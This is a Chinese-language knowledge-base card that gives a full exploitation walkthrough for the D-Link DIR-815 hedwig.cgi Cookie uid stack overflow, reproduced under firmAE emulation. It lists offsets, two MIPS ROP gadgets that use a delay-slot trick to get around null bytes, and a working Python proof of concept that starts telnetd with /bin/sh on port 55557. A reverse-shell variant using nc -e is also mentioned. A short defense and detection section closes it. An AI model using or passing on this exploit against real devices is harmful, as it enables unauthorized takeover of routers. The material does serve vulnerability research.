---
id: dir815-hedwig-firmae-gdbserver-delay-slot-telnetd-rop
title: firmAE 仿真复现 DIR-815 hedwig.cgi Cookie uid 栈溢出：gdbserver follow-fork 跟子进程、cyclic 定位偏移 1009，0x158c8 的 jalr 延迟槽 addiu 修正 system-1 后 0x159cc 传栈上 telnetd 命令
type: scenario
domain: binary
path: binary/pwn/stack
technique: dir815-hedwig-firmae-gdbserver-delay-slot-telnetd-rop
tags:
- binary
- pwn
- stack-overflow
- mips
- mipsel
- router
- firmware
- cgi
- rop
- dlink
- dir-815
- firmae
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1047
  verified_at: '2026-12-10T16:44:55+08:00'
  notes: 已对照原文与全部30张图片核对：binwalk解包warning、hedwig.cgi软链cgibin、image_sign/var-tmp门槛（图12/22）、POST方式、偏移1009与s0=973（图48/50）、gadget 0x159cc与0x158c8（图52/56）、libc 0x77f34000+system 0x53200、firmAE Debugger选2/4与gdbserver attach 2364、gdb follow-fork child、telnet 55557得BusyBox msh均与图相符；与既有两张DIR815卡为同漏洞不同payload变体（本卡0x158c8延迟槽自增+firmAE工作流），dedup_review并列理由成立；正文未明确受影响版本区间，未填正确
url: /docs/binary/pwn/stack/dir815-hedwig-firmae-gdbserver-delay-slot-telnetd-rop/
draft: false
kb_aliases:
- DIR-815 hedwig.cgi 仿真复现
- firmAE gdbserver 栈溢出调试
- hedwig.cgi uid 偏移 1009
- MIPS jalr 延迟槽 addiu system-1
- telnetd -l /bin/sh -p 55557
---

## 一句话结论

没有真机时，可用 firmAE 对 D-Link DIR-815 固件做系统级仿真，在仿真终端里 `ps` 找到 httpd/cgibin 进程、用内置 gdbserver 附加，gdb-multiarch 以 `follow-fork-mode child` + `detach-on-fork off` 跟进 CGI fork 出的子进程；向 `/hedwig.cgi` 发送 Cookie `uid=` 超长 cyclic 串即可实测返回地址偏移 1009、`$s0` 偏移 973。利用时因 `sprintf` 会在 `\x00` 处截断，`system`（libc+0x53200，低字节 0x00）不能直接写入，于是链上放 `system-1`，先用 gadget `move $t9,$s5; jalr $t9; addiu $s0,$s0,1` 的**延迟槽**把 `$s0` 自增回 `system`，再用 gadget `addiu $s5,$sp,0x10; ... move $t9,$s0; jalr $t9; move $a0,$s5` 把栈上命令指针放入 `$a0`，执行 `system("telnetd -l /bin/sh -p 55557 & ls &")` getshell。

## 原理

- **漏洞点**：DIR-815 固件的 `/htdocs/web/hedwig.cgi` 是 `/htdocs/cgibin` 的软链接；`main` 按 argv[0] 文件名分发到 `hedwigcgi_main`。请求须为 POST，`cgibin_parse_request` 解析后，`sess_get_uid` 从 Cookie 中按 `=` 分割键值，键为 `uid` 时把值（等号后内容，长度不限）作为 uid。该值经 `sobj_get_string` 后在 `hedwigcgi_main` 中两次不限长 `sprintf` 进 1024 字节栈缓冲区（第二处为目标溢出点），且两次之间值不变，因此 Cookie 中的 `uid=` 内容完全可控地写入栈上。
- **为什么是第二条 gadget 的延迟槽**：MIPS 的 `jalr` 跳转后其下一条指令（分支延迟槽）仍会执行。`sprintf` 以 C 字符串处理，`system` 地址 0x77f87200（libc 基址 0x77f34000+0x53200）低字节为 `\x00`，直接写会被截断；写 `system-1`（0x77f871ff，字节 ff 71 f8 77 无 0x00）绕过截断，然后利用 `move $t9,$s5; jalr $t9; addiu $s0,$s0,1` 这条 gadget：`jalr` 的延迟槽执行 `addiu $s0,$s0,1`，把 `$s0` 从 `system-1` 修正为 `system`，同时 `$t9` 已由 `move $t9,$s5` 设为第二条 gadget 地址。
- **为什么栈上命令能进 `$a0`**：第二条 gadget `addiu $s5,$sp,0x10; move $a1,$s3; move $a2,$s1; move $t9,$s0; jalr $t9; move $a0,$s5` 先令 `$s5=$sp+0x10`（指向 payload 尾部命令串），`move $t9,$s0` 把 `$t9` 设为 `system`，`jalr $t9` 的延迟槽 `move $a0,$s5` 把命令指针放入第一个参数寄存器，于是 `system(cmd)`。
- **MIPS 特性**：mips-32 小端路由器固件通常无 NX，栈可执行，但本链不需要 shellcode；另注意 MIPS I/D cache 分离，若改用栈上 shellcode 需先触发 cache flush（如 `sleep(1)`）。
- **调试原理**：cgibin 由 httpd fork 执行，直接附加父进程断不到漏洞代码，`set follow-fork-mode child` 让 gdb 跟随 fork 出的子进程，`set detach-on-fork off` 保留另一端，配合 firmAE 自带 gdbserver 即可在仿真环境中对 HTTP 触发的漏洞实时单步。

## 触发条件

- 目标固件的 `/hedwig.cgi`（指向 cgibin）可从 Web 访问，且能在 firmAE（或同源 qemu system）中仿真启动。
- 请求为 POST；Cookie 含 `uid=<超长串>`，长度足以覆盖到返回地址（>1009+4）。
- 进程能走到第二处 sprintf 之前：`/etc/config/image_sign` 可读（缺失时进程报 `unable to read signature!` 退出，仿真环境需手工创建）、`/var/tmp` 可写（要 `fopen("/var/tmp/temp.xml","w")` 成功）。
- 固件为 mips32 小端、uClibc 0.9.30.1，libc 基址固定（未开 ASLR，qemu/仿真下 0x77f34000），目标 gadget 偏移与本例一致（不同固件需重新找 gadget 与偏移）。
- 溢出串会被 `sprintf` 当字符串处理：payload 中不能含 `\x00`，因此所有地址字节需无空字节（`system-1` 技巧的前提）。

## 利用步骤

1. `binwalk -Me dir815.bin` 解包固件；`find` 定位 `hedwig.cgi`，确认其为 `/htdocs/cgibin` 软链接；IDA 反编译 cgibin，从 `main` 跟到 `hedwigcgi_main`、`cgibin_parse_request`、`sess_get_uid`，确认 Cookie `uid` 经两次 `sprintf` 进入 1024 字节栈缓冲区。
2. 启动仿真：`sudo ./run.sh -c dlink <固件>` 检查可仿真；`sudo ./run.sh -d dlink <固件>` 进入调试模式，选 2 连接 shell，浏览器访问 192.168.0.1 确认 Web 服务起来。
3. 仿真 shell 中 `ps` 找到 http 服务进程 pid（如 2364）；退出 shell，选 4 启动 gdbserver，输入该 pid。
4. 本机 gdb-multiarch：
   `set architecture mips`、`set follow-fork-mode child`、`set detach-on-fork off`、`target remote 192.168.0.1:1337`。
5. 另开终端发 PoC（pwntools `cyclic(0x500)` 作为 Cookie `uid=` 的值，POST `/hedwig.cgi`），gdb 中断后持续 `ni` 单步到返回，用崩溃处覆盖的 4 字节 `cyclic_find` 得返回地址偏移 **1009**；再按 `$s0~$s7,$fp,$sp` 在栈中地址依次递增的布局，用 cyclic 定位 `$s0` 偏移 **973**。用 1009 处写 `abcd` 复测确认。
6. 取 libc 基址 0x77f34000，`system` 偏移 0x53200；用 ROPgadget 在 libuClibc 中找两条 gadget：`0x159cc : addiu $s5,$sp,0x10; move $a1,$s3; move $a2,$s1; move $t9,$s0; jalr $t9; move $a0,$s5` 与 `0x158c8 : move $t9,$s5; jalr $t9; addiu $s0,$s0,1`。
7. 构造 payload：`cyclic(973)` 填到 `$s0`；`$s0=system-1`；`$s1` 任意；`$s2~$fp`（7 个字）全填 gadget1 地址（保证 `$s5=gadget1`）；返回地址（偏移 1009）= gadget2；之后 4 个字占位（`sp+0x10` 所指之前）；最后放命令串 `telnetd -l /bin/sh -p 55557 & ls & `。发送后 gadget2 延迟槽修正 `$s0`，gadget1 以 `$a0=命令串` 调 `system`。
8. 用 `telnet 192.168.0.1 55557` 连上 shell，`ls` 验证。

## PoC

```python
import http.client
from pwn import *

conn = http.client.HTTPConnection("192.168.0.1")
libc = 0x77f34000
system1 = libc + 0x531ff  # system-1（system=libc+0x53200 低字节为 \x00，会被 sprintf 截断）
gadget1 = libc + 0x159cc  # addiu $s5,$sp,0x10; ... move $t9,$s0; jalr $t9; move $a0,$s5
gadget2 = libc + 0x158c8  # move $t9,$s5; jalr $t9; addiu $s0,$s0,1

payload  = cyclic(973).decode()          # 到 $s0
payload += p32(system1).decode('latin-1') # $s0 = system-1
payload += "cccc"                        # $s1 任意
payload += p32(gadget1).decode('latin-1') * 7  # $s2~$fp，使 $s5=gadget1
payload += p32(gadget2).decode('latin-1')      # 偏移 1009 返回地址
payload += "dddd" * 4                    # 使 sp+0x10 指向命令串
payload += "telnetd -l /bin/sh -p 55557 & ls & "

headers = {
    'Content-Length': '21',
    'Connection': 'close',
    'Host': '192.168.0.1',
    'Cookie': 'uid=' + payload,
    'Content-Type': 'application/x-www-form-urlencoded',
}
conn.request("POST", "/hedwig.cgi", body="password=123&uid=3Rd4", headers=headers)
print(conn.getresponse().status)
conn.close()
```

验证：`telnet 192.168.0.1 55557` 得到 `/bin/sh`（仿真/真机 libc 基址 0x77f34000 时）。

## 变体与关联

- 同一溢出点存在其它载荷变体：用 libc 内 `/bin/sh` 字符串配合 `addiu $s0,$s0,1` 类 gadget（ret2system("/bin/sh")），或用 `nc -e` 反弹；本条用两 gadget 配合把命令写在栈上，无需依赖 libc 内字符串。
- `system-1` + 延迟槽自增是 MIPS sprintf/strcpy 类字符串溢出的通用绕过空字节手法；若找不到 `addiu $s0` 延迟槽 gadget，可改用 `jalr` 前一条 `move $t9` 与独立 `addiu` 拼接。
- 仿真替代：firmAE 不可用时可用 qemu-system-mipsel + 手工网络/nvram 适配，或 qemu user 模式加 `-g` 与 `-E` 环境变量直接调 cgibin，此时 libc 基址需另行确定（如 0x3ff38000）。
- CGI 由 httpd fork 执行，`follow-fork-mode child` 是此类调试的关键设置；PHP-CGI、Lua CGI 等 fork 模型同理。

## 检测与防御

- 将 `sprintf` 改为 `snprintf` 并限制 Cookie uid 长度；对 Cookie 做长度与字符白名单校验。
- 编译期开启 canary、NX、PIE/ASLR，去除可执行栈。
- 检测：`/hedwig.cgi` 收到含二进制地址字节的超长 `uid` Cookie；CGI 进程异常崩溃；设备出现 `telnetd` 监听异常端口或 `nc` 子进程。
